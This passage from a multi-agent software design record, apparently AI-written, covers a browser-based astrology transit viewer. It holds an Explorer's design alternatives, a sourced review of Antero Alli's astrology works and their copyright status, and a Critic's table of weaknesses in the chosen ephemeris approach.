**Idea:** Answers question (c). AC-17 is a **switch**: time known → full chart; "ora sconosciuta" → no Asc/MC/houses, natal Moon excluded. Real knowledge of birth time is not binary: a person may know "verso le 3 del pomeriggio", "mattina", "dopo cena", or "non lo so". Replace the checkbox with an **interval** input, a start and an end time with presets ("mattina", "pomeriggio", "sera", "notte", "esatta", "sconosciuta" = the whole day). The engine computes the natal chart at the interval's two ends (and, for the Ascendant, at the midpoint). Each natal body is drawn on the wheel as a **short arc** (its sweep during the interval) and not as a point: Uranus, Neptune and Pluto shrink to a dot, Mercury and the Moon become visible wedges. A transit's status becomes one of three: **"certo"** (the aspect is inside the orb at every instant of the interval), **"possibile"** (inside at some of them), **"escluso"**. The table shows the first two with a badge, and the page never needs the rule "exclude the Moon", because the Moon's wedge would simply be wide and most Moon transits would come out "possibile". The Ascendant and the houses are drawn as bands if the interval is narrow enough and omitted if it spans more than a chosen angle. This preserves the Architect's honest numbers (the Moon's up to ±7.6° over half a day) but shows them instead of deciding for the user.
**Why it is worth considering:** a user who knows "circa le 15" today gets *no* Moon and no Ascendant, which is a worse result than a chart that admits ±30 minutes; the cone turns the unknown time from a missing feature into a visible quantity.

### Alternative 5 — "Pacchetto a strati" (separability by data contract, so the engine is a replaceable cartridge)
**Technique:** Lateral Thinking (move sideways from "which ephemeris" to "which *file format* would let any ephemeris plug in").
**Idea:** Answers question (b), and D1's "scorporata" requirement. Approach A makes the C2 *function interface* `(body, instantMs) → lon` the separation seam, so the engine must be code that is loaded and called. Move the seam from the code to the **data**. Define a small, versioned, plain-data contract: "ephemeris packet v1" = a JSON object `{epoch range, step, bodies:{Sole:[…], Luna:[…], …}}` holding **Chebyshev (or polynomial) coefficients per body per segment** (the shape of real ephemeris files). The page contains only a ≈1 KB evaluator of such polynomials (a dozen lines) and a loader that accepts a packet from three places: (i) inlined in the file (first phase, single-file AC-01 still met); (ii) a sibling `ephemeris.json` (later phase; the page needs a way to read it from `file://` without `fetch`, for example a `<script src="ephemeris.js">` that assigns `window.EPHEMERIS_PACKET`, which works from `file://` where `fetch` does not); (iii) a file the user selects with `<input type=file>` (no server, works in every browser). The packet would be *generated offline* from whatever engine one likes (astronomy-engine, VSOP87, Swiss Ephemeris) by a separate generator script, and not shipped with the page. Swapping the engine, or moving it out of the page, means regenerating the packet. The page code never changes. Idea nested inside: the generator can **publish its own self-test**: a handful of `(instant → longitude)` pairs inside the packet, so the page can check at load that the packet is not corrupted.
**Why it is worth considering:** it turns "scorporare la libreria" from a refactor into a file move, and the engine becomes data the operator could inspect.

### Alternative 6 — "Il cielo che parla da solo" (no ephemeris in the page: the page asks the operator's own computer's astronomy, nothing else)
**Technique:** Challenge ("why must the page *compute* planetary positions at all?"), applied to the Architect's unstated premise that the positions come from code inside the page.
**Idea:** This challenges the Architect's recommendation at its root and also answers (b). The operator said *"solo javascript su browser"*. Today's browsers already contain a lot of astronomy-adjacent machinery (date and time zones via `Intl`, trigonometry), but no ephemeris. So the premise "positions must be computed in the page" is a choice, not a given. Consider a **two-artifact design** that remains pure browser JavaScript: (1) the **viewer page**, which contains *no* planetary theory and knows only geometry and descriptions, and (2) a **position source** the page accepts through a defined input: the same packet as in Alternative 5, but a *time-limited slice* (for example "from 1 month before to 1 month after today", at 10-minute resolution, about 10 bodies × 8,800 samples, a few hundred KB and with delta encoding far less). The viewer interpolates between samples (cubic Hermite, accuracy far better than 0.1° at 10-minute spacing even for the Moon, by the analogy with how mapping apps interpolate GPS fixes; I have *not* checked this numerically, the Optimizer/Scientist would). The slice is produced by a separate, plain-JavaScript tool page (also one HTML file) that embeds the heavy library; the viewer is tiny, has no library, and stays small and auditable. The natal chart is the one place that needs positions at an arbitrary past instant: the same tool page produces a **natal packet** for the user once (one birth instant, ten longitudes plus Asc/MC), which the viewer stores in `localStorage`. The viewer then needs the library only when the slice runs out (a banner says "dati di posizione scaduti il …", Art. 17).
**Why it is worth considering:** it makes the "library separated out" decision of D1 true from day one, shrinks the viewer to a few tens of KB, and moves all astronomy trust to one tool page that can be verified separately.

### Alternative 7 — "Il cielo come orologio" (the wheel as a clock with the transit as a flowing hand; time geometry as the first principle)
**Technique:** Analogies (a tide table / lunar-calendar clock in which a few fast hands and slow hands share a dial) combined with Provocation (PO: "the transit list is not a list at all").
**Idea:** Approach A starts from *state*: a snapshot of which transits are active now. Start instead from **motion**. Every body has an angular speed, which the Architect already computes for applying/separating and retrograde (AC-31, AC-34). Draw each transiting body on the wheel with a **short motion tail** whose length is proportional to its speed over the next N hours (Moon: long; Pluto: invisible), pointing the way it is going (backwards for retrograde). A transit is now an object with a **direction in time**: its aspect line gets a small arrowhead showing applying or separating, and the table row shows "si avvicina / si allontana" taken from the same number. The user sees at a glance that a Moon–Venus square is a passing thing and a Saturn–Sun opposition is the slow event of the month. Optionally the 60-second refresh (AC-35) can be shown with a smooth drift of the tails and nothing else (no timeline UI, so the out-of-scope "forecast" item is respected: the tail is length, not a date).
**Why it is worth considering:** the page's main promise is "in tempo reale", and a snapshot with no sense of movement hides the very quantity that distinguishes fast transits from slow ones.

### Alternative 8 — "Due voci" (description generator as two separate, labelled voices instead of one blended text)
**Technique:** Lateral Thinking, prompted by Part B below (the Coordinator's D5 question), not by feasibility. It uses what Part B found about Alli's approach being a different framework, and no Alli content.
**Idea:** Approach A's describer builds **one** Italian sentence from slots in one keyword table (L0 `KEYWORDS`), and D5 now asks that table to combine English Wikipedia vocabulary with a second author's concepts. If two frameworks disagree, blending them in one sentence can produce text that contradicts itself. Instead keep **two independent describers behind the same triple** `(body, aspect, natal point)`: Voce 1 "Lessico standard" (Wikipedia-derived), Voce 2 "Lettura esperienziale (A. Alli)" (only where a source for that triple was actually supplied, otherwise nothing is shown, and a missing Voce 2 is **not** invented from Voce 1). The table shows Voce 1 in the description column and Voce 2 in an expandable second line or a second column; the wheel's tooltip shows both with the same labels. AC-32 (non-empty, specific, mentions all three) is met by Voce 1 alone; AC-33 (traceable to a named source) is met per voice, with the source named beside each text. Because each voice is its own table with its own source and licence line, the CC BY-SA notice attaches to Voce 1 only, and Alli's attributed material stays visibly separate (see Part B, point 3).
**Why it is worth considering:** it answers "what if the two sources contradict each other" structurally instead of by editorial judgement, and it keeps a licence boundary visible in the page.

### Alternative 9 — "Il transito che vince" (PROVOCATION, labelled: it deliberately drops the table)
**Technique:** Provocation (PO): "the page shows exactly one transit, the tightest one, in full, and everything else is a tick mark".
**Idea:** This **drops the operator's requirement of a table with all transits** and is out of scope as an alternative. I record it only as a provocation so that the Critic can reverse-engineer what it shows. The page would give the full-screen description for the single tightest active transit, with the remaining transits as small ticks on the wheel's rim, expandable on click. What survives the reversal: **an emphasis ranking** that the Architect's AC-44/AC-45 only hint at. The table could carry a "transito principale" marker (not in the spec) on the one tightest transit, shown in both wheel and table, and with a larger description. That version is compatible with the operator's requirements.
**Why it is worth considering:** most real-time sessions have 5–15 active transits and the spec gives them equal weight in layout; a deliberate "lead item" may be what a first-time user (AC-19) needs.

### Coverage of the Architect's three questions and of Art. 3
| Architect's pointer | Ideas | Note |
|---|---|---|
| (a) AC-59 glyph de-overlap, AC-58 glyph trap | Alt 2 (radial lanes, true-longitude stems), Alt 3 (numbered discs; glyphs moved to legend and table), Alt 1 (information moved from lines to a rim ring) | Alt 3 removes the font dependency from the wheel; Alt 2 replaces iterative relaxation by a deterministic rule |
| (b) alternatives to a vendored 116 KB blob; separable later (D1) | Alt 5 (data-contract "ephemeris packet", loaded inline, as a sibling script or by file picker), Alt 6 (viewer without engine + separate tool page that produces time-limited slices) | Alt 5 moves the seam from a function to a data format; Alt 6 removes the engine from the viewer entirely |
| (c) alternatives to "ora sconosciuta" (AC-17) | Alt 4 (birth-time *interval* with arcs on the wheel and certo/possibile/escluso transit status) | Also touches the Architect's local-noon proposal |
| Different first principle (Art. 3) | Alt 1 (geometry of fixed windows instead of pairwise tests), Alt 6 (positions are an input, not a computation), Alt 7 (motion, not state, is the unit) | none of these restates Approach A |

**Techniques used (at least two required):** Challenge (1, 6), Inversion (1), Biomimicry (2), Random Entry (3), Analogies (4, 7), Lateral Thinking (5, 8), Provocation (7, 9). One idea derived from biomimicry: Alt 2. Ideas derived from analogy: Alt 4 (forecast cone), Alt 7 (clock or tide hand). Challenges to the Architect: Alt 1, Alt 5, Alt 6 (the strongest), and the section below.

### Challenge to Architect's recommendation
Step 3 recommended Approach A and defended it carefully against Approaches B–E. Every one of those options shares the same hidden premises. The Architect compared *how to compute*; the Explorer asks whether the page should compute at all, and what the page's picture is. The premises challenged, and what appears when each is removed:

1. **"Positions are computed inside the page, behind a function `(body, instantMs) → lon`."** Remove it, and the library is no longer the only thing that can sit behind the seam: a *data packet* can (Alt 5), or the page can have *no* engine and only a viewer (Alt 6). D1 now says the library must be separated later; the Architect's design makes that a code refactor behind an interface, and the alternatives make it a file move. What I cannot see from here, and leave to Steps 5/6/7, is what each costs in `file://` loading, in trust (a packet is unverified input) and in the AC-23 independence argument.
2. **"One immutable snapshot = a point in time."** Remove it, and the unit of the page becomes a *trajectory*: speed and direction (Alt 7) or a birth-time *interval* (Alt 4). The snapshot guarantees that wheel and table agree (AC-54/55). It does not make the transit meaningful. Note that the Architect already computes speed for AC-31/34 and then does not use it for anything visual.
3. **"A transit is a line between two glyphs on the wheel."** Remove it, and the orb can become a width on a ring (Alt 1) and the glyph problem a callout-numbering problem (Alt 3), which avoids both the emoji trap (finding 7) and the unprototyped de-overlap (R8).
4. **"AC-17 is a switch."** The Architect refined it to "local noon plus uncertainty per body"; the Explorer suggests going all the way to an interval (Alt 4). This would mean AC-17 returning to Step 2 for rewording, which is a real cost.
5. **"One keyword table with one source."** Part B shows that the operator's D5 mixes two sources with different frameworks. Remove "one table" and the generator can keep sources apart (Alt 8).

**What does not move:** the Architect's accuracy evidence (0.0218° worst case, Horizons-compared) is not challenged. All the ideas above sit above or beside that layer.

**Note on Art. 3.** Several of these ideas will be rejected by the Critic, for good reasons (more UI surface, a new data format, input validation, more AC rewrites). Rejection is the Critic's job. The value I claim for the list is that a second instance of the same model, given the same Step 3, would have been unlikely to produce Alt 1, 4, 6 or 8, because Step 3's framing leads straight to "compare ephemeris options and keep the wheel as lines".

### Coordinator-requested fact-finding (not part of the Explorer's role)

[EXPLORER]: The Coordinator asked this step to establish, before Step 7, the facts behind operator decision D5: description keywords from English Wikipedia, "supplemented with the explanations and concepts of Antero Alli". Art. 5 applies. **I wrote nothing about Alli's concepts from memory.** Everything below was fetched on **2026-11-15** with `websearch` and `webfetch`. [READ] means I read it in the fetched page named. [UNVERIFIED] means I did not read it, or it is a search-snippet only, or it is my inference. This section contains no keyword table and no description text. Where I paraphrase what a page says about *the framework*, the sentence is short and the page is cited.

**Pages actually fetched and read (all 2026-11-15):**
- P1 https://en.wikipedia.org/wiki/Antero_Alli (revision 1383229258; Wikipedia text under CC BY-SA 4.0)
- P2 https://verticalpool.com/books.html (his catalogue site; "Vertical Pool")
- P3 https://verticalpool.com/XApreface.html (preface by Rick Levine to *Experiential Astrology*)
- P4 https://verticalpool.com/XAintro.html (author introduction, signed "October 3, 2021")
- P5 https://verticalpool.com/XAtoc.html (table of contents of *Experiential Astrology*)
- P6 http://verticalpool.com/astroterms.html ("Astrologikal Terms: key words and my definitions for them")
- P7 https://verticalpool.com/astro6.html ("Astrology as Archetypal Language: The Planets as Forces", "©1999-2015")
- P8 https://verticalpool.com/astro7.html ("Outside Shocks! Uranus, Neptune & Pluto Transits", "© 2004 - 2021 Antero Alli")
- P9 https://verticalpool.com/astro3.html (excerpt of *Astrologik*, "©1999")
- P10 https://originalfalcon.com/experiential-astrology.php (publisher's product page)
- P11 https://freewillastrology.com/beauty/archives/17/astrology-as-an-archetypal-language (a republication of P7's essay on another site, "©1999-2002")
- P12 https://verticalpool.com/sitemap.html and https://verticalpool.com/books-print.html (catalogue pages)
Not fetchable (HTTP 404): https://verticalpool.com/writings.html and https://verticalpool.com/astro.html. I did not read any book in full; no full text of any Alli astrology book was found openly available on these pages.

#### B1. Which works by Antero Alli are relevant to astrology, transits or planetary archetypes
Facts, each with where I read it:
- **Person.** [READ, P1] Arto Antero Alexander Alli, 11 November 1952 – 9 November 2023, Finnish-born astrologer, filmmaker, theatre director and writer, lived in Portland, Oregon. **He is deceased.**
- ***Experiential Astrology: From the Map to the Territory*** — [READ, P2, P10] 2022; 228 pages; The Original Falcon Press; ISBN 978-1-61869-715-8; second edition 2023 (P2). Its table of contents [READ, P5] includes a section "Transits, Rites of Passage", with items for nodal axis returns and transits of Jupiter, Saturn and Chiron, and for transits of Uranus, Neptune and Pluto "as Outside Shocks"; and a section "The Six Major Aspects" listing conjunction, trine, sextile, square, opposition and quincunx. I read the table of contents and the author's introduction only, not those chapters.
- ***Astrologik: The Oracular (also "Interpretive") Art of Astrology*** — [READ, P2] "1999. Vertical Pool Publications. 216 pages, illustrated. Preface by Steven Forrest", described as out of print, with a scanned PDF sold at $15 by the author. [READ, P1] Wikipedia lists it as 1990, Vigilantero Press. **The two dates disagree** and I could not tell whether 1999 is a revised edition; Levine's preface (P3) says he read it "back in 1990". Mark the year [UNVERIFIED].
- ***Letters, Essays & Premonitions: An Astrologikal Journal*** — [READ, P2] 1993, Vigilantero Press, 131 pages, "22 essays … with a focus on Uranus, Neptune and Pluto transits"; sold as paper copies by the author.
- ***The Vertical Oracle*** (1996, with Sylvi Pickering(-Alli)) — [READ, P2] a 52-card neo-tarot "with a book of interpretations and astrological references by Antero Alli"; out of print.
- **Web essays on his own site** [READ]: P6 (glossary of terms), P7 ("The Planets as Forces"), P8 ("Outside Shocks!", which says it is a backup of pp. 128–136 of *Astrologik*), P9 (an excerpt of *Astrologik* on oracular astrology, a stance essay with no planetary keywords), and others listed in the site map (P12): "Mercury Retrograde", an essay on the 2001/02 Saturn/Pluto oppositions, "Five Big Misconceptions About Astrology".
- **Overlap with this project's scope.** What I read online covers (i) a one-line gloss for each of Sun, Moon, Mercury, Venus, Mars, Jupiter, Saturn, Uranus, Neptune and Pluto, **plus Chiron** (P7; Chiron is outside A6), and a paragraph for each; (ii) a long essay on Uranus, Neptune and Pluto transits (P8), which also gives one example of a specific pair (Uranus conjunct Venus) and discusses transits through houses; (iii) a glossary (P6). I found **nothing online that I read about** the aspects by type (sextile, square, trine, opposition) as such, or about transits by the Sun, Moon, Mercury, Venus, Mars, Jupiter or Saturn to natal points. Those topics are in the book chapters listed in P5, which I did not read. Therefore, Step 7 cannot get Alli material for all 5 × 10 × 12 triples from the open web; at most it could get material for the outer planets and the ten bodies' general "forces".

#### B2. Copyright and licence status
- [READ] P7 carries "Antero Alli ©1999-2015"; P8 "© 2004 - 2021 Antero Alli"; P9 "©1999 Antero Alli"; P11 (a copy on Rob Brezsny's site) "By Antero Alli ©1999-2002". The glossary P6 shows no notice at all in the text I fetched (I checked the raw page for "©", "copyright", "licen[sc]e" and "rights reserved": none found). **A missing notice does not mean the text is free to reuse; I am not claiming either.**
- [READ] I found **no licence statement** (no Creative Commons, no "free to reproduce", no terms-of-use) on any of P2–P9, P12. [READ, P10] The publisher page shows only "The Original Falcon Press © 2026" in its footer and an excerpt of the author's introduction; no per-book licence.
- [READ, P2, P12] The books are sold commercially (print through The Original Falcon Press; *Astrologik* as a $15 PDF through the author). This is evidence that they are commercial products, and not that any specific licence applies.
- [READ, P1] The author died on 9 November 2023. **Who holds the rights now (estate, publisher, spouse) I could not establish**, and nothing I read says. [UNVERIFIED].
- [READ, P2 and P12] The site gives a contact address (`verticalsource@gmail.com`) for orders and enquiries; I did not write to it, and [UNVERIFIED] who reads it now.
- [UNVERIFIED] I did not read the Wikipedia article on him for any licence of his works; P1 is CC BY-SA 4.0 for *its own* text only.
- The copy of the "Planets as Forces" essay on Brezsny's site (P11) differs in wording from the copy on his own site (P7; for example, the lists of keywords per planet are not identical, and P7 adds Chiron). **Several versions exist, so a citation must name the page and version used.** [READ, P7 vs P11]

#### B3. Can any of this be reused in a derived page, or only quoted/paraphrased?
- **What is freely *readable*:** [READ] the essays P6, P7, P8, the introduction P4 and the preface P3, on his own site, without login or payment.
- **What I did *not* find:** any licence that allows copying, translating or adapting the text into another work. [READ, absence] This is **an absence of evidence in the pages I fetched** and not a finding that reuse is forbidden; other pages of the site, the books' copyright pages and the publisher's terms were not read.
- **What follows for a derived page [INFERRED, not legal advice]:** the visible notices are "©" and no free licence, so (1) verbatim text in the page, and (2) a systematic Italian translation of his text (a translation is normally also a form of reuse), would need his rights-holder's permission, which I did not find; (3) short quotation with attribution, and (4) the page paraphrasing a few *ideas* in its own words with a citation, are the realistic options on what I read. Whether (3) and (4) are acceptable for a local, non-distributed experiment is for the operator to judge, and I cannot say what the law requires in his jurisdiction.
- **Interaction with the Wikipedia source [INFERRED]:** the Architect found that CC BY-SA 4.0 (Wikipedia) would put a share-alike condition on adapted text (Step 3, "Descriptions"). Text of Alli's, being "©" with no free licence found, cannot be put under that licence without his rights-holder's permission, so **text derived from both should not be merged into one CC BY-SA description** unless the Alli part is paraphrase or short quotation. Alternative 8 keeps the two voices separate for this reason.

#### B4. Is Alli's approach a different framework? How to attribute it?
Only what I read:
- **[READ, P3, P6, P4] Different vocabulary.** He re-names planets as "forces", houses as "states" and signs as "styles", and house rulers as "governors"; P6 gives these as alternative names in its definitions ("sometimes called FORCE", "STATES", "STYLE"). Levine's preface (P3) says explicitly that this re-naming is deliberate.
- **[READ, P4] He states that parts of his approach contradict tradition.** He rejects the traditional notions of planets being "exalted", "in detriment" or "in fall" by sign, and the notion that there is a "bad" or "horrible" chart (his words in P4: "nonsense"). He says every chart item is a "tendency, not an absolute".
- **[READ, P8, P7, P6] Stance on transits.** He understands transits as "a technique for measuring the timing of change — but not its causes" (P8), says the planets do not cause events (P7, P8), and calls Uranus, Neptune and Pluto transits "outside shocks" which he calls "neither positive or negative but neutral" (P8). P6 defines "transits" in a similar way and classes aspects as a relationship between planets.
- **[READ, P6] His aspect list is not the page's.** P6 lists conjunction "(0-5 degrees)", opposition, trine, quincunx, sextile, semi-sextile and square. The page's A7 has the five Ptolemaic aspects only and A8 gives orbs of 1–3° for transits. This is a difference of convention, not a contradiction, but a description that mentions a "0–5°" orb would be inconsistent with the page's own orb table.
- **[INFERRED] Is the mix risky?** The Architect's plan (Step 3) marks each aspect as fluid or tense from Wikipedia ("easy/hard" classification, [READ in Step 3]). Alli states, in the pages I read, that he rejects a "bad chart" idea and treats everything as neutral tendencies. I did **not** read any text of his that classifies the square or the trine, so I cannot say whether he contradicts the "tense/fluid" labels or not. What I can say is that the *stance* differs (fate-neutral, experiential, and with no "good/bad" labels), so a single sentence that says "tense, difficult" and also "neutral shock" could contradict itself. That is a risk for Step 5/7, not a finding.
- **Cleanest attribution on the page [INFERRED, my suggestion]:** a separate, labelled voice or block (see Alt 8), named after the work and page: author, title, year, URL or ISBN, and a statement that the text is the page's own short paraphrase of that author's ideas or a short quotation, "non riproduce il testo dell'autore e non è approvata da lui o dai suoi eredi". Since the page's AC-05 already says that interpretations are symbolic and not advice, one footer can carry both source lines (Wikipedia, CC BY-SA 4.0, with link and revision; Alli, with title and URL). The version cited must be named, because P7 and P11 differ.

#### B5. If no usable source can be established: what the operator must supply
I **did** find usable *readable* sources, but **not** a licence for reuse, and not text for most of the page's 600 triples. So Step 7 is not blocked on a guess **if** the operator accepts one of these choices. The operator needs to tell the Coordinator:
1. **Scope of the Alli supplement.** Is it enough to use only what is openly readable (P6 glossary, P7 essay on the forces, P8 essay on outer-planet transits)? That covers the ten bodies in general and the outer-planet transits, but not the aspect-by-aspect or inner-planet transit descriptions.
2. **Or** name the **book chapter** to use ("Transits, Rites of Passage" or "The Six Major Aspects" in *Experiential Astrology*, 2022/2023, ISBN 978-1-61869-715-8, or *Astrologik*), and **supply the text** (or his own notes on it); I could not read these chapters, and nothing may be written from memory.
3. **Rights decision.** Whether a short attributed paraphrase (no verbatim text, no full translation) is acceptable for this local experiment, or whether the operator wants to ask the rights holder first (contact on the site: `verticalpool.com`, `verticalsource@gmail.com`; whether anyone answers is unknown).
4. **Conflict rule.** If Alli's framing and Wikipedia's "tense/fluid" labels disagree for a triple, which wins, or should both voices be shown separately (Alt 8)?
5. **Page versions.** Which version of "The Planets as Forces" (P7 vs P11) is the cited one.

**Retrieval date for all of Part B: 2026-11-15.** Nothing in Part B is legal advice.

### Next step
Step 5 — CRITIC, in a new session. The Critic should rank Alternatives 1–8 (and the Architect's Approach A) by risk and may reject any of them. Alt 9 is a provocation and is not a proposal. Part B items B5.1–B5.5 are open for the operator before Step 7. This session did not write code, did not create the HTML page, did not start Step 5, did not close the cycle, did not commit to git, and changed no file other than this append.

## Step 5 — Critic

[CRITIC]: Weakness analysis for cycle 001. I read Step 1, Step 2 (A1–A13, AC-01…AC-61, UX Coherence Check, open items), Step 3 in full, Step 4 in full, the two Coordinator/operator sections (D1–D6 and the D5 revision), `agents/03-critic.md`, the Step 5 section and the UX standing-item rule of `protocols/operational-cycle.md`, `protocols/ux-coherence.md`, and Constitution Art. 3, 5, 6, 16, 17, 20. I did not fetch any external source; my own checks are labelled **[RAN]**. I do not re-do the Destroyer's adversarial work (Step 6), I do not critique the problem statement (Step 1), and I do not design the solution beyond mitigation paths.

**Confidence:** Medium-High. High on the geometry/time/verification defects I could reproduce; Medium on the licence and scope questions, where I rely on what Steps 2–4 read.

**Assumptions I work under (all from the operator, stated as binding):**
- D1: embed `astronomy-engine` now, kept behind the C2 seam `(body, instantMs) → lon` so it can be split out later.
- D2: tolerance 0.1° (A9) stands. D3: Placidus, Asc/MC/houses suppressed at |φ| ≥ 66.5°. D4: reject non-existent local times; pre-1970 caution note.
- D5 (revised): **English Wikipedia only** this cycle; Alli out of scope; keep the pluggable description-source seam for later.
- D6: undecided → interaction tests (T8) and Firefox (T9) are PENDING_HUMAN, operator as owner.

**Evidence discipline.** In this session I ran three checks in `C:\Users\U422756\AppData\Local\Temp\opencode\arch3` (the Architect's scratch dir; nothing created in `C:\projects\astr`): (i) the ecliptic-frame difference using the same `astronomy-engine` 2.1.19 the Architect verified; (ii) the AC-27 arcminute rounding behaviour using plain arithmetic. Everything else is my reading of Steps 2–4 or inference, and is labelled so. I did not verify the Architect's Horizons figures, the glyph screenshots, the tzdata behaviour, or the Placidus numbers; I treat those as the Architect's [RAN] results on trust, not as mine.

**Process check (UX Coherence standing item):** Steps 2 and 3 **both** contain a full `### UX Coherence Check` block (Step 2 lines 104–121; Step 3 lines 428–440). Therefore there is **no process finding** to raise under the Critic role rule; I proceed to address Q3 and Q5 independently in a dedicated section below.

### Approach A — Embedded `astronomy-engine` + own thin layers (recommended; the thing that will be built)

I take this as the primary target. Findings that the Architect already listed as its own trade-offs (black box, no update path, Horizons-tuned) are built on, not repeated.

| # | Finding | Severity | Mitigation |
|---|---------|----------|-----------|
| A1 | **The only in-browser accuracy smoke test cannot detect the most likely geometry bug.** The Architect's browser test computed Jupiter at **J2000.0** (25.2541998° vs Horizons 25.2530685°, Δ 0.0011°). At J2000 the "ecliptic of date" frame and the fixed "ecliptic of J2000" frame nearly coincide, so the test cannot tell them apart. I measured the difference between `Rotation_EQJ_ECT` (ecliptic of date) and `Rotation_EQJ_ECL` (J2000 ecliptic) for Jupiter with the same library [RAN]: **−1.3918° at 1900-01-01, −0.0039° at J2000.0, +1.4136° at 2100-12-31.** Choosing the wrong rotation would therefore be a ~1.4° error — **14× outside AC-22** and outside every orb — yet the J2000 smoke test would show it as "0.001° error, looks fine", and no automated in-browser test at J2000 exists. This is exactly a same-model off-by-frame trap: it passed at the one instant where it is invisible. | **High** | Run the in-browser check (via `Astr.verify` + `--dump-dom`) at **1900-01-01 and 2100-12-31** against the Horizons/Ect values already recorded in the cycle record, not only at J2000. Add a Node core assertion that L1 uses the date-equinox rotation and that the Julian-epoch convention matches. Pin the exact `astronomy-engine` symbol name in the Step 7 plan so the Builder does not pick `Rotation_EQJ_ECL`. |
| A2 | **AC-27 is self-contradictory under a naive rounding implementation.** AC-27 requires 29.999° → "Ariete 29°59′" and 359.999° → "Pesci 29°59′". I checked the arithmetic [RAN]: sign=floor(lon/30), then `Math.round(minutes)` of 0.999°×60 = 59.94 → **60**, i.e. "Ariete 30°00′", which is invalid and contradicts the AC (it should be Toro 0°00′). AC-27's stated outputs are only reachable if arcminutes are **truncated (floor)**, not rounded. The AC pins the expected values, but the rule ("truncate") is nowhere stated as the rule; the Builder can satisfy the spirit and fail the AC. | Medium | State explicitly in Step 7: arcminutes are **truncated** toward zero; carry to the next degree/sign only when the degree itself changes. Add fixtures at 29.999, 29.99999, 30.000, 359.999, 0.000 and at exact minute boundaries. (Note the display then under-states by up to 1′; acceptable at 0.1° tolerance but worth one line of documentation.) |
| A3 | **"Independent" verification is only partly independent, and the options table's strongest margin for the chosen approach rests partly on a self-claim.** (a) The Architect states plainly [RAN] that Swiss Ephemeris (Moshier) and JPL Horizons agree to 0.00065°, and that the `astronomy-engine` author tests against Horizons/NOVAS. But Moshier's ephemeris is itself derived from JPL numerical integrations (DE404 family), and Horizons is JPL; so "two independent references" are two *implementations* over a shared JPL ancestry, not two independent theories. A shared JPL/theory bias cannot be caught by either. The Architect already admits an "AC-23 independence" caveat but then leans on the Swiss-vs-Horizons agreement as if it were stronger than it is. (b) Approach A's dense-sweep margin ("≥4.5×") has **no** dense sweep at all — it is the author's ±1′ READ claim plus a 404-sample Node run; Approach B at least has a 20,000-instant sweep. So the "A has the larger measured margin" claim compares a dense sweep (B) against a sparse sweep (A). | Medium | (a) Add one genuinely independent anchor for at least a few instants: a published almanac value, a Meeus worked example, or an astrologer-grade site, and record its source. Keep Swiss+Horizons as the main pair and label the shared-ancestry caveat in the validation matrix. (b) Run a dense sweep (≥20,000 instants) for **A**, not only for B, or downgrade the "≥4.5×" statement to "≥4.5× on 404 samples, no dense sweep". Step 9 must do this; it is the differentiator the recommendation is built on. |
| A4 | **The Architect reads "DevTools remote debugging is disallowed" as if DevTools as a whole were unavailable, and that quietly downgrades several Must-have ACs to "unverifiable".** The observed message [Step 3, RAN] is about **remote debugging** (the automation/DevTools-protocol channel). Manual DevTools (the Network tab, the Elements panel) is a different thing and is not blocked by that message. Because of the conflation, T5 (AC-02, zero network — Must-have), T7 (AC-48–53) and T8 (AC-47/51/39) are written as if a human could not check them; AC-02 in particular was left "PENDING until demonstrated" after a failed `--log-net-log`, and the page's most load-bearing Must-have (no network) is thus at risk of being treated as met by assertion. | **High** | Distinguish *automation* (blocked) from *manual inspection* (available): a human opens the file and reads the DevTools **Network** tab for AC-02, and performs the click/hover/Esc steps for AC-47/51/39. Write those as concrete *manual* test steps with expected output (Art. 16 allows PENDING_HUMAN only with steps + owner). Automate only what `--dump-dom`/`--screenshot` can do. Record `--log-net-log` as a second, independent method if it can be made to finish. |
| A5 | **Firefox is a Must-have in two ACs (AC-01, AC-58) and is not installed; the glyph result was measured only in an HTML `<div>`, not inside SVG, and only in Edge/Chrome.** AC-58 is Must-have and names Firefox; the emoji trap the Architect found [RAN] was reproduced in HTML, and the Architect says so. If glyphs render as coloured emoji inside SVG `<text>` (a distinct rendering path from an HTML div), AC-58 fails outright on a browser the operator will actually use. | **High** | (1) Do the SVG-specific screenshot check in Edge/Chrome **before** declaring AC-58, and re-run on Firefox on any machine that has it (operator or CI). (2) Adopt the zero-font-risk fallback (draw the glyphs as short SVG `<path>` symbols; see Alt 3) if the font path is not confirmed in SVG — this removes the whole class of risk rather than mitigating it. Do not let Step 9 mark AC-58 met on the strength of an HTML-div screenshot. |
| A6 | **D1's separation seam is a function boundary, but the library also exposes a global `Astronomy`; nothing enforces that only C2 touches it.** The operator explicitly wants the library separable later. If the Builder calls `Astronomy.*` from L3 (`engine`), L5 (`view`) or L6 (`app`) — natural when adding retrograde, sidereal time or obliquity — the "C2-only" seam leaks and a later "scorporo" becomes a real refactor, exactly what D1 wanted to avoid. | Medium | Add a cheap mechanical guard: a Step 9 check that the string `Astronomy.` appears only inside the C2 region (or that L3+ reference only the C2 functions), plus a note in the Step 7 plan that sidereal time/obliquity are exposed **through C2** (`ascMc`), never by calling the library from above. |
| A7 | **AC-24/AC-25 hide a time-resolution trap the tolerance does not cover, and the ACs are written as if they did.** The Architect measured [RAN] that the Ascendant moves ~0.193–0.446°/min at 42°N and ~10°/min at 66°N, so the user's minute-resolution birth time alone is ±0.1–0.2° at 42°N and up to ±5° at 66°N. AC-25 tests *computation given an exact instant* (correct), but a Step 9 reader could conclude "Asc within 0.1°" is a statement about the displayed chart. It is not, and the page will display an Ascendant that is uncertain by more than the tolerance for every real user. | Medium | State on the page and in the matrix that the 0.1° Asc/MC tolerance is a *computation* tolerance and that the true Ascendant is uncertain by roughly ±0.2° at 42°N (and far more at high latitude) from the input's minute resolution (R4 already says this; make it a displayed notice, not only a cycle-record note). Keep AC-25's reference instant identical in page and reference, including the UT1/UTC convention. |
| A8 | **The description text is proven traceable, not correct — and the design may read as if it were.** AC-32/33 are met "by construction" from a slot table, and AC-33 verifies the text contains the expected slots. That checks *traceability to the table*, not that the table's astrology is right (A13 accepts that), but the risk is that Step 9's "15 random triples" is reported as validation of the descriptions. Also, the D5 revision pushes the two-source conflict out of scope but leaves the Wikipedia "tense/fluid" labels as the only nature labels, which the Explorer noted Alli's stance would have contradicted (now moot, but it shows the labels are editorial). | Low | Keep AC-33's wording as "traceable", never "verified correct"; say so in Step 9. Add one test that distinguishes the five aspect natures and the conjunction-depends-on-bodies rule (so a mis-map that still contains the slot words is caught). |
